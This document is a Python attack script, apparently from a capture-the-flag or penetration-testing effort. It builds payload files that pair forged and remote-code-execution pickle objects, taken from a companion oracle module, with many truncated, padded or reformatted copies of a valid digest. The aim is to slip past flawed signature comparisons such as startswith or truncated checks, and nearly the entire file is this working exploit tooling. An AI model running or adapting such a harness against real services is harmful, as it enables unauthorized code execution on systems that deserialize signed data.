#!/usr/bin/env python3
"""Build payloads for digest prefix/suffix/truncated comparison bugs."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "digest-truncation-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_remote_variant_b64s() -> list[tuple[str, bytes]]:
    dirs = sorted((HERE / "rce-gadget-output").glob("*/remote_flag"))
    if not dirs:
        return []
    out = []
    for path in sorted(dirs[-1].glob("*.b64.txt")):
        out.append((path.stem.replace(".b64", ""), path.read_bytes().strip()))
    return out


def digest_variants(valid: str) -> list[tuple[str, str]]:
    lengths = [0, 1, 2, 4, 8, 12, 16, 24, 32, 40, 48, 56, 63, 64]
    variants: list[tuple[str, str]] = []
    for n in lengths:
        variants.append((f"prefix_{n}", valid[:n]))
        variants.append((f"suffix_{n}", valid[-n:] if n else ""))
    variants.extend(
        [
            ("valid_plus_00", valid + "00"),
            ("valid_plus_deadbeef", valid + "deadbeef"),
            ("00_plus_valid", "00" + valid),
            ("deadbeef_plus_valid", "deadbeef" + valid),
            ("half_prefix_half_suffix", valid[:32] + valid[-32:]),
            ("every_other_even", valid[::2]),
            ("every_other_odd", valid[1::2]),
            ("valid_with_colon_mid", valid[:32] + ":" + valid[32:]),
            ("valid_with_dash_mid", valid[:32] + "-" + valid[32:]),
            ("jsonish_digest", '{"digest":"' + valid + '"}'),
            ("bytes_repr_digest", "b'" + valid + "'"),
        ]
    )
    seen = set()
    out = []
    for label, digest in variants:
        key = (label, digest)
        if key in seen:
            continue
        seen.add(key)
        out.append((label, digest))
    return out


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_digest = sample["digest"]
    forged_b64 = base64.b64encode(oracle.forged_pickle(sample))
    rce_sources = [("default_rce", base64.b64encode(oracle.rce_pickle(sample)))]
    rce_sources.extend(latest_remote_variant_b64s())

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    selected = []

    targets = [("forged", forged_b64)] + [(f"rce_{name}", b64) for name, b64 in rce_sources]
    for target_name, b64_payload in targets:
        for digest_label, digest_text in digest_variants(valid_digest):
            inner = b64_payload + digest_text.encode("utf-8")
            body = binascii.hexlify(inner)
            fname = safe(f"{len(selected):03d}_{target_name}_{digest_label}.bak")
            dst = payload_dir / fname
            dst.write_bytes(body)
            selected.append(
                {
                    "label": digest_label,
                    "verifier_decoder": "digest_logic",
                    "loader_decoder": "same_b64_payload",
                    "loader_target": target_name,
                    "digest_text": digest_text,
                    "digest_len": len(digest_text),
                    "selected_file": str(dst.relative_to(HERE)),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "tests buggy digest comparisons such as startswith/substr/truncated compare/falsy handling",
                }
            )

    manifest = {
        "valid_sample": 5,
        "valid_digest": valid_digest,
        "selected_count": len(selected),
        "selected": selected,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# digest_truncation_payloads",
        "",
        f"valid_digest: `{valid_digest}`",
        f"selected_count: {len(selected)}",
        f"payload_dir: `{payload_dir.relative_to(HERE)}`",
        "",
    ]
    for rec in selected[:120]:
        lines.append(
            f"- target=`{rec['loader_target']}` digest=`{rec['label']}` len={rec['digest_len']} "
            f"file=`{rec['selected_file']}`"
        )
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if selected else 1


if __name__ == "__main__":
    raise SystemExit(main())
